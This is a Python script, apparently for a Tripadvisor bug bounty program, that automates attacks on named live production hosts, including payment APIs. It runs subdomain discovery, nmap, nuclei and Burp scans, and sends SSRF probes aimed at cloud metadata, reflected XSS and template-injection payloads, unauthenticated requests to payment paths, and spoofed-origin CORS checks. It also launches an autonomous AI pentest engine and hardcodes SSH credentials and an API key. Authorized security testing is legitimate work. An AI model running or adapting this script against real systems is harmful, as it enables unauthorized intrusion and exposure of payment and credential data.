#!/usr/bin/env python3
"""
Tripadvisor Bug Bounty Scanner
Tiers:
  Tier 1 (P1=$5000): api.production.cde.tamg.cloud, partnerapi*.tapayments.com, walletproxy*.tapayments.com
  Tier 2 (P1=$3000): www.tripadvisor.com, api.tripadvisor.com, gwapi*.tripadvisor.com
  Tier 3 (P1=$1500): Any publicly accessible Tripadvisor web asset

RULES:
  - User-Agent MUST contain "bugcrowd"
  - Account names must contain "bugcrowd"  
  - No interaction with legitimate properties/customers
  - Focus areas: tamg.cloud services, payment APIs, GraphQL
  - API Key for testing: adf6d1b8-0aca-4b0c-a492-50530aadd7aa
  
OOS: ir.tripadvisor.com, *.tripadvisor.cn, *.tripadvisor.*/Trips, spotlight*, 
     careers.tripadvisor.com, Viator, TheFork, CruiseCritic, etc.
"""
import asyncio
import json
import os
import sys
import time
import urllib.parse

os.environ['LOG_LEVEL'] = 'INFO'

TRIPADVISOR_API_KEY = "adf6d1b8-0aca-4b0c-a492-50530aadd7aa"

# Custom UA with "bugcrowd" as required
UA = "Mozilla/5.0 (bugcrowd-agenticscanner/1.0; +security-research)"
CUSTOM_HEADERS = f"-H 'User-Agent: {UA}'"

OOS_PATTERNS = [
    'ir.tripadvisor.com', 'tripadvisor.cn', '/Trips', '/Mobile',
    '/engineering', '/WidgetEmbed', 'spotlight', 'careers.tripadvisor.com',
    'tripadvisoradexpress', 'tripadvisorwifi', 'bokun.io', 'bokun.is',
    'bokun.com', 'bokun.app', 'taplus', 'tripadvisor-plus', 'tripadvisorplus',
    'experiences.zone', 'travelermail.com', 'bokunmobile',
    'cruisecritic.com', 'thefork.com', 'jetsetter.com', 'seatguru.com',
    'viator.com', 'helloreco.com',
]

def is_in_scope(url: str) -> bool:
    """Check if URL is in scope for Tripadvisor."""
    url_lower = url.lower()
    for oos in OOS_PATTERNS:
        if oos in url_lower:
            return False
    return True

def ssh_cmd(cmd: str, timeout: int = 300) -> str:
    """Run command on Kali VM."""
    import paramiko
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect('192.168.1.77', 22, 'kali', 'kali', timeout=10)
    _, stdout, stderr = c.exec_command(cmd, timeout=timeout)
    out = stdout.read().decode(errors='replace')
    err = stderr.read().decode(errors='replace')
    c.close()
    return out + err

def run_burp_scan(target_url: str) -> str:
    """Launch Burp Suite REST API scan."""
    scan_config = json.dumps({
        "urls": [target_url],
        "scan_configurations": [
            {"type": "NamedConfiguration", "name": "Audit checks - all except time-based detection methods"}
        ]
    })
    
    print(f"  [BURP] Launching: {target_url}")
    result = ssh_cmd(
        f"curl -s -X POST 'http://127.0.0.1:1337/v0.1/scan' "
        f"-H 'Content-Type: application/json' "
        f"-d '{scan_config}' -w '\\n%{{http_code}}' 2>&1",
        timeout=30
    )
    return result.strip()

def check_burp_results(task_id: str) -> dict:
    """Check Burp scan progress."""
    result = ssh_cmd(
        f"curl -s 'http://127.0.0.1:1337/v0.1/scan/{task_id}' 2>&1",
        timeout=30
    )
    try:
        return json.loads(result)
    except:
        return {"raw": result[:500]}

# ═══════════════════════════════════════════════════════════════
# PHASE 1: ASSET DISCOVERY
# ═══════════════════════════════════════════════════════════════

def discover_tripadvisor_assets():
    """Discover tamg.cloud subdomains and other assets."""
    print("\n[*] Phase 1: Tripadvisor Asset Discovery")
    print("=" * 60)
    
    all_targets = {}
    
    # Tier 1 targets (payment — highest value)
    tier1 = [
        'api.production.cde.tamg.cloud',
        'partnerapi.tapayments.com',
        'partnerapi1.tapayments.com',
        'partnerapi2.tapayments.com',
        'walletproxy.tapayments.com',
        'walletproxy1.tapayments.com',
        'walletproxy2.tapayments.com',
    ]
    
    # Tier 2 targets
    tier2 = [
        'www.tripadvisor.com',
        'api.tripadvisor.com',
        'service.platform.tripadvisor.com',
        'gwapi.tripadvisor.com',
        'gwapi1.tripadvisor.com',
        'gwapi2.tripadvisor.com',
    ]
    
    # Check Tier 1 & 2 alive status
    for tier_name, targets in [("Tier1", tier1), ("Tier2", tier2)]:
        print(f"\n  [{tier_name}] Checking {len(targets)} targets...")
        for t in targets:
            for scheme in ['https']:
                url = f"{scheme}://{t}"
                code = ssh_cmd(
                    f"curl -s -o /dev/null -w '%{{http_code}}' "
                    f"{CUSTOM_HEADERS} --connect-timeout 10 '{url}' 2>/dev/null",
                    timeout=20
                )
                code = code.strip()
                if code and code != '000':
                    print(f"    {url} -> {code}")
                    all_targets[url] = {"tier": tier_name, "code": int(code) if code.isdigit() else 0}
    
    # Tier 3: Discover tamg.cloud subdomains (Focus area per announcement)
    print("\n  [Tier3] Discovering tamg.cloud subdomains...")
    tamg_subs = ssh_cmd(
        f"subfinder -d tamg.cloud -silent -timeout 60 2>/dev/null | sort -u | head -150",
        timeout=120
    )
    tamg_list = [s.strip() for s in tamg_subs.strip().split('\n') if s.strip() and 'tamg.cloud' in s]
    # Filter out sandbox (-sbx) — lower priority per scope
    prod_tamg = [s for s in tamg_list if '-sbx' not in s]
    sbx_tamg = [s for s in tamg_list if '-sbx' in s]
    
    print(f"    Found {len(prod_tamg)} production + {len(sbx_tamg)} sandbox tamg.cloud subs")
    
    # Check alive tamg.cloud targets
    if prod_tamg:
        tamg_str = '\n'.join(prod_tamg)
        alive_tamg = ssh_cmd(
            f"echo '{tamg_str}' | httpx -silent -status-code -title "
            f"-H 'User-Agent: {UA}' -timeout 10 -threads 20 "
            f"-mc 200,201,301,302,401,403,405 2>/dev/null | head -80",
            timeout=120
        )
        for line in alive_tamg.strip().split('\n'):
            line = line.strip()
            if line and 'tamg.cloud' in line:
                url = line.split()[0] if ' ' in line else line
                if not url.startswith('http'):
                    url = f"https://{url}"
                all_targets[url] = {"tier": "Tier3", "code": 200, "extra": line}
    
    # Also discover tripadvisor.com subdomains
    print("\n  [Tier3] Discovering tripadvisor.com subdomains...")
    ta_subs = ssh_cmd(
        f"subfinder -d tripadvisor.com -silent -timeout 60 2>/dev/null | sort -u | head -100",
        timeout=120
    )
    for sub in ta_subs.strip().split('\n'):
        sub = sub.strip()
        if sub and is_in_scope(sub):
            all_targets[f"https://{sub}"] = {"tier": "Tier3", "code": 0}
    
    print(f"\n[+] Total targets discovered: {len(all_targets)}")
    for url, info in sorted(all_targets.items(), key=lambda x: x[1]['tier']):
        print(f"    [{info['tier']}] {url} ({info.get('code', '?')})")
    
    return all_targets

# ═══════════════════════════════════════════════════════════════
# PHASE 2: RECON & FINGERPRINTING
# ═══════════════════════════════════════════════════════════════

def recon_phase(targets: dict):
    """Deep recon on key targets."""
    print("\n[*] Phase 2: Reconnaissance")
    print("=" * 60)
    
    findings = []
    
    # Nmap Tier 1 (payment endpoints — most valuable)
    print("\n  [*] Nmap: Tier 1 payment endpoints")
    for url in targets:
        if targets[url]['tier'] == 'Tier1':
            host = url.replace('https://', '').replace('http://', '').split('/')[0]
            nmap_out = ssh_cmd(
                f"nmap -sV -sC --top-ports 100 -T3 --open {host} 2>/dev/null | head -40",
                timeout=120
            )
            if 'open' in nmap_out.lower():
                print(f"    {host}:\n{nmap_out[:300]}")
                findings.append({"type": "nmap", "tier": "Tier1", "host": host, "data": nmap_out})
    
    # Nuclei on all Tier 1 + Tier 2
    high_value = [url for url, info in targets.items() if info['tier'] in ('Tier1', 'Tier2')]
    if high_value:
        urls_str = '\n'.join(high_value[:15])
        print(f"\n  [*] Nuclei: {len(high_value[:15])} high-value targets")
        nuclei_out = ssh_cmd(
            f"echo '{urls_str}' | nuclei -severity critical,high,medium "
            f"-H 'User-Agent: {UA}' -timeout 10 -retries 1 -rate-limit 10 "
            f"-silent 2>/dev/null | head -50",
            timeout=300
        )
        if nuclei_out.strip():
            print(f"    Nuclei findings:\n{nuclei_out[:800]}")
            for line in nuclei_out.strip().split('\n'):
                if line.strip():
                    findings.append({"type": "nuclei", "data": line})
    
    # Tier 2: API exploration with provided key
    print(f"\n  [*] Tripadvisor API exploration (key: {TRIPADVISOR_API_KEY[:12]}...)")
    api_endpoints = [
        f"http://api.tripadvisor.com/api/partner/2.0/doc?key={TRIPADVISOR_API_KEY}",
        f"https://api.tripadvisor.com/api/partner/2.0/location/search?key={TRIPADVISOR_API_KEY}&searchQuery=test",
    ]
    for ep in api_endpoints:
        api_out = ssh_cmd(
            f"curl -s {CUSTOM_HEADERS} '{ep}' 2>/dev/null | head -50",
            timeout=20
        )
        if api_out.strip() and '404' not in api_out and 'error' not in api_out.lower():
            print(f"    [+] API response from: {ep[:80]}")
            print(f"        {api_out[:200]}")
    
    # GraphQL discovery on all targets
    print("\n  [*] GraphQL endpoint discovery...")
    gql_paths = ['/graphql', '/gql', '/api/graphql', '/v1/graphql', '/query', '/graphql/v2']
    for url in list(targets.keys())[:20]:
        for gpath in gql_paths:
            test_url = f"{url}{gpath}"
            gql_out = ssh_cmd(
                f"curl -s -o /dev/null -w '%{{http_code}}' "
                f"{CUSTOM_HEADERS} "
                f"-H 'Content-Type: application/json' "
                f"-d '{{\"query\":\"{{__typename}}\"}}' "
                f"'{test_url}' 2>/dev/null",
                timeout=10
            )
            code = gql_out.strip()
            if code and code not in ['000', '404', '503', '502', '400']:
                # Check introspection
                intro = ssh_cmd(
                    f"curl -s {CUSTOM_HEADERS} "
                    f"-H 'Content-Type: application/json' "
                    f"-d '{{\"query\":\"{{__schema{{queryType{{name}}types{{name kind}}}}}}\"}}' "
                    f"'{test_url}' 2>/dev/null | head -200",
                    timeout=15
                )
                if '__schema' in intro or 'queryType' in intro:
                    print(f"    [!!] GraphQL INTROSPECTION: {test_url}")
                    findings.append({
                        "type": "graphql_introspection",
                        "severity": "medium",
                        "url": test_url,
                        "evidence": intro[:500]
                    })
                elif code in ['200', '401', '403', '405']:
                    print(f"    [?] GraphQL endpoint ({code}): {test_url}")
    
    return findings

# ═══════════════════════════════════════════════════════════════
# PHASE 3: VULNERABILITY TESTING
# ═══════════════════════════════════════════════════════════════

def exploit_phase(targets: dict, recon_findings: list):
    """Test for vulnerabilities — OWASP Top 10+ focus."""
    print("\n[*] Phase 3: Vulnerability Testing (OWASP Top 10+)")
    print("=" * 60)
    
    findings = []
    tested_urls = set()
    
    # ── Tier 1: Payment API testing (highest bounty) ──
    print("\n  [Tier1] Payment API Security Tests")
    tier1_urls = [u for u, i in targets.items() if i['tier'] == 'Tier1' and i.get('code', 0) not in (0, 000)]
    
    for url in tier1_urls:
        # IDOR / Auth bypass tests
        print(f"    [*] Auth bypass test: {url}")
        for path in ['/api/v1/transactions', '/api/v1/users', '/api/v1/cards', 
                     '/payments', '/wallet', '/balance', '/refund']:
            test_url = f"{url}{path}"
            out = ssh_cmd(
                f"curl -s -w '\\n%{{http_code}}' {CUSTOM_HEADERS} '{test_url}' 2>/dev/null | tail -5",
                timeout=15
            )
            lines = out.strip().split('\n')
            code = lines[-1].strip() if lines else ''
            body = '\n'.join(lines[:-1])
            if code in ['200', '201'] and body and len(body) > 10:
                print(f"      [!] Accessible without auth: {test_url} ({code})")
                findings.append({
                    "type": "auth_bypass",
                    "severity": "critical",
                    "tier": "Tier1",
                    "url": test_url,
                    "evidence": body[:300]
                })
        
        # SSRF test on payment endpoints
        for param in ['url', 'callback', 'webhook', 'redirect_url', 'return_url']:
            ssrf_url = f"{url}?{param}=http://169.254.169.254/latest/meta-data/"
            ssrf_out = ssh_cmd(
                f"curl -s {CUSTOM_HEADERS} '{ssrf_url}' 2>/dev/null | head -10",
                timeout=15
            )
            if any(x in ssrf_out.lower() for x in ['ami-id', 'instance-id', 'security-credentials']):
                print(f"      [!!] SSRF on Tier1: {ssrf_url}")
                findings.append({
                    "type": "ssrf",
                    "severity": "critical",
                    "tier": "Tier1",
                    "url": ssrf_url,
                    "evidence": ssrf_out[:300]
                })
    
    # ── Tier 2: Main website testing ──
    print("\n  [Tier2] www.tripadvisor.com Testing")
    
    # Crawl main pages to find parameters
    print("    [*] Crawling for parameters...")
    crawl_pages = [
        'https://www.tripadvisor.com/',
        'https://www.tripadvisor.com/Search',
        'https://www.tripadvisor.com/Hotels',
        'https://www.tripadvisor.com/Restaurants',
        'https://www.tripadvisor.com/Attractions',
    ]
    
    discovered_params = set()
    for page in crawl_pages:
        page_out = ssh_cmd(
            f"curl -sL {CUSTOM_HEADERS} '{page}' 2>/dev/null | "
            f"grep -oP '(name|id)=\"[^\"]+\"' | sort -u | head -20",
            timeout=30
        )
        for match in page_out.strip().split('\n'):
            if '=' in match:
                param = match.split('=')[1].strip('"')
                if param and len(param) < 50:
                    discovered_params.add(param)
    
    print(f"    [+] Found {len(discovered_params)} form parameters")
    
    # XSS on search/query endpoints
    print("    [*] XSS testing on search endpoints...")
    xss_payloads = [
        '"><svg/onload=alert(1)>',
        "'-alert(document.domain)-'",
        '{{constructor.constructor("return this")()}}',  # Angular SSTI
        '${7*7}',  # Template injection
        '<img src=x onerror=alert(1)>',
    ]
    
    search_endpoints = [
        'https://www.tripadvisor.com/Search?q=',
        'https://www.tripadvisor.com/TypeAheadJson?action=API&query=',
    ]
    
    for ep in search_endpoints:
        for payload in xss_payloads:
            enc = urllib.parse.quote(payload)
            test_url = f"{ep}{enc}"
            xss_out = ssh_cmd(
                f"curl -sL {CUSTOM_HEADERS} '{test_url}' 2>/dev/null | "
                f"grep -c '{payload[:12]}' 2>/dev/null",
                timeout=20
            )
            count = xss_out.strip()
            if count and count.isdigit() and int(count) > 0:
                # Verify — get actual response
                verify = ssh_cmd(
                    f"curl -sL {CUSTOM_HEADERS} '{test_url}' 2>/dev/null | "
                    f"grep '{payload[:15]}' | head -3",
                    timeout=15
                )
                if payload[:10] in verify:
                    print(f"    [!!] XSS REFLECTED: {ep}... payload: {payload[:30]}")
                    findings.append({
                        "type": "xss",
                        "severity": "high",
                        "tier": "Tier2",
                        "url": test_url,
                        "payload": payload,
                        "evidence": verify[:300]
                    })
    
    # CORS on API endpoints
    print("    [*] CORS testing on APIs...")
    api_urls = [u for u in targets if 'api' in u.lower() or 'gwapi' in u.lower()]
    for url in api_urls:
        cors_out = ssh_cmd(
            f"curl -sI {CUSTOM_HEADERS} "
            f"-H 'Origin: https://evil-bugcrowd-test.com' '{url}' 2>/dev/null | "
            f"grep -i 'access-control'",
            timeout=15
        )
        if 'evil-bugcrowd-test.com' in cors_out.lower():
            # Check if credentials mode
            if 'true' in cors_out.lower():
                sev = 'high'
            else:
                sev = 'medium'
            print(f"    [!!] CORS reflects origin: {url} (severity: {sev})")
            findings.append({
                "type": "cors",
                "severity": sev,
                "tier": "Tier2",
                "url": url,
                "evidence": cors_out[:300]
            })
    
    # SSRF/Open Redirect on gwapi endpoints
    print("    [*] SSRF/Redirect testing on gateway APIs...")
    for url in [u for u in targets if 'gwapi' in u.lower()]:
        for path in ['/proxy', '/fetch', '/redirect', '/image', '/url']:
            for param in ['url', 'target', 'redirect', 'callback']:
                test_url = f"{url}{path}?{param}=http://169.254.169.254/latest/meta-data/"
                ssrf_out = ssh_cmd(
                    f"curl -s {CUSTOM_HEADERS} '{test_url}' 2>/dev/null | head -5",
                    timeout=15
                )
                if any(x in ssrf_out.lower() for x in ['ami-id', 'instance-id', 'security-credentials', 'metadata']):
                    print(f"    [!!] SSRF: {test_url}")
                    findings.append({
                        "type": "ssrf",
                        "severity": "critical",
                        "tier": "Tier2",
                        "url": test_url,
                        "evidence": ssrf_out[:300]
                    })
    
    # ── Tier 3: tamg.cloud exploitation ──
    print("\n  [Tier3] tamg.cloud Service Testing")
    tamg_targets = [u for u, i in targets.items() if 'tamg.cloud' in u]
    
    for url in tamg_targets[:20]:
        # Exposed services / dashboards
        for path in ['/', '/api', '/health', '/status', '/metrics', '/debug', '/env',
                     '/actuator', '/actuator/env', '/actuator/health', '/console',
                     '/.env', '/config', '/swagger', '/swagger-ui.html', '/api-docs',
                     '/graphql', '/admin', '/internal', '/_debug']:
            test_url = f"{url}{path}"
            if test_url in tested_urls:
                continue
            tested_urls.add(test_url)
            
            out = ssh_cmd(
                f"curl -s -o /dev/null -w '%{{http_code}}' {CUSTOM_HEADERS} "
                f"'{test_url}' 2>/dev/null",
                timeout=10
            )
            code = out.strip()
            if code and code in ['200', '201', '401']:
                body = ssh_cmd(
                    f"curl -s {CUSTOM_HEADERS} '{test_url}' 2>/dev/null | head -30",
                    timeout=15
                )
                if any(x in body.lower() for x in ['swagger', 'api-docs', 'openapi', 
                       'actuator', 'spring', 'debug', 'password', 'secret', 'token',
                       'database', 'credentials']):
                    severity = 'high' if any(x in body.lower() for x in ['password', 'secret', 'token', 'credentials']) else 'medium'
                    print(f"    [!] Exposed service ({code}): {test_url}")
                    findings.append({
                        "type": "info_disclosure",
                        "severity": severity,
                        "tier": "Tier3",
                        "url": test_url,
                        "evidence": body[:300]
                    })
    
    return findings

# ═══════════════════════════════════════════════════════════════
# PHASE 4: BURP SUITE ACTIVE SCAN
# ═══════════════════════════════════════════════════════════════

def burp_phase(targets: dict) -> list:
    """Launch Burp Suite REST API scans on key targets."""
    print("\n[*] Phase 4: Burp Suite Active Scanning")
    print("=" * 60)
    
    burp_tasks = []
    
    # Prioritize Tier 1 and 2 targets
    scan_urls = []
    for url, info in sorted(targets.items(), key=lambda x: x[1]['tier']):
        if info.get('code', 0) not in (0, 000) and info['tier'] in ('Tier1', 'Tier2'):
            scan_urls.append(url)
    
    # Add key Tier 3 (tamg.cloud) targets
    for url, info in targets.items():
        if 'tamg.cloud' in url and info.get('code', 0) not in (0, 000):
            scan_urls.append(url)
    
    scan_urls = scan_urls[:10]  # Max 10 concurrent Burp scans
    
    for url in scan_urls:
        try:
            task_id = run_burp_scan(url)
            burp_tasks.append({"url": url, "task_id": task_id})
            time.sleep(1)  # Rate limit Burp launches
        except Exception as e:
            print(f"    [!] Burp failed for {url}: {e}")
    
    return burp_tasks

# ═══════════════════════════════════════════════════════════════
# PHASE 5: AI DEEP SCAN
# ═══════════════════════════════════════════════════════════════

def ai_deep_scan(targets: dict):
    """Launch AgenticScanner AI on highest-value targets."""
    print("\n[*] Phase 5: AI-Driven Deep Analysis")
    print("=" * 60)
    
    from agenticscanner.agents.agentic_pentest import AgenticPentestEngine
    from agenticscanner.ai.provider import AIProvider
    from agenticscanner.config import AppConfig
    
    cfg = AppConfig()
    ai = AIProvider(cfg)
    
    # AI scan on Tier 1 (payment endpoint — highest bounty)
    priority_targets = [
        ('https://api.production.cde.tamg.cloud', 30, 'Tier1'),
        ('https://www.tripadvisor.com', 35, 'Tier2'),
    ]
    
    all_ai_findings = []
    for target_url, iterations, tier in priority_targets:
        print(f"\n  [AI] Deep scan: {target_url} ({tier}, {iterations} iterations)")
        try:
            engine = AgenticPentestEngine(
                target=target_url,
                max_iterations=iterations,
                output_dir=f'./reports/tripadvisor/{tier.lower()}',
                ai=ai,
                enable_rag=True,
            )
            result = asyncio.run(engine.run())
            ai_findings = result.get('findings', [])
            all_ai_findings.extend(ai_findings)
            print(f"  [+] AI found {len(ai_findings)} findings on {target_url}")
        except Exception as e:
            print(f"  [!] AI scan error: {e}")
    
    return all_ai_findings

# ═══════════════════════════════════════════════════════════════
# MAIN
# ═══════════════════════════════════════════════════════════════

def main():
    print("""
╔══════════════════════════════════════════════════════════════╗
║     Tripadvisor Bug Bounty — AgenticScanner Edition         ║
║     Tier 1: Payment APIs ($5000 P1)                         ║
║     Tier 2: Main Site ($3000 P1)                            ║
║     Tier 3: tamg.cloud Services ($1500 P1)                  ║
║     User-Agent: bugcrowd-agenticscanner                     ║
╚══════════════════════════════════════════════════════════════╝
    """)
    
    start = time.time()
    all_findings = []
    
    # Phase 1: Asset Discovery
    targets = discover_tripadvisor_assets()
    
    # Phase 2: Recon
    recon_findings = recon_phase(targets)
    all_findings.extend(recon_findings)
    
    # Phase 3: Vulnerability Testing
    vuln_findings = exploit_phase(targets, recon_findings)
    all_findings.extend(vuln_findings)
    
    # Phase 4: Burp Suite
    burp_tasks = burp_phase(targets)
    
    # Phase 5: AI Deep Scan (optional — takes time)
    if '--no-ai' not in sys.argv:
        ai_findings = ai_deep_scan(targets)
        all_findings.extend([{"type": "ai", "data": str(f)} for f in ai_findings])
    
    duration = time.time() - start
    
    # ── Results Summary ──
    print(f"\n{'='*60}")
    print(f"  TRIPADVISOR SCAN COMPLETE — {len(all_findings)} findings in {duration:.0f}s")
    print(f"  Burp scans running: {len(burp_tasks)}")
    print(f"{'='*60}")
    
    for sev in ['critical', 'high', 'medium']:
        sev_findings = [f for f in all_findings if f.get('severity') == sev]
        if sev_findings:
            print(f"\n  {sev.upper()} ({len(sev_findings)}):")
            for f in sev_findings:
                tier = f.get('tier', '?')
                print(f"    [{tier}] {f['type']}: {f.get('url', 'N/A')[:80]}")
    
    # Save findings
    os.makedirs('./reports/tripadvisor', exist_ok=True)
    with open('./reports/tripadvisor/findings.json', 'w') as fp:
        json.dump(all_findings, fp, indent=2, default=str)
    print(f"\n  Findings saved to: reports/tripadvisor/findings.json")
    
    # Save Burp task IDs for later checking
    if burp_tasks:
        with open('./reports/tripadvisor/burp_tasks.json', 'w') as fp:
            json.dump(burp_tasks, fp, indent=2)
        print(f"  Burp tasks saved to: reports/tripadvisor/burp_tasks.json")
        print(f"  Check Burp results later with: check_burp_results(<task_id>)")
    
    return all_findings

if __name__ == '__main__':
    main()
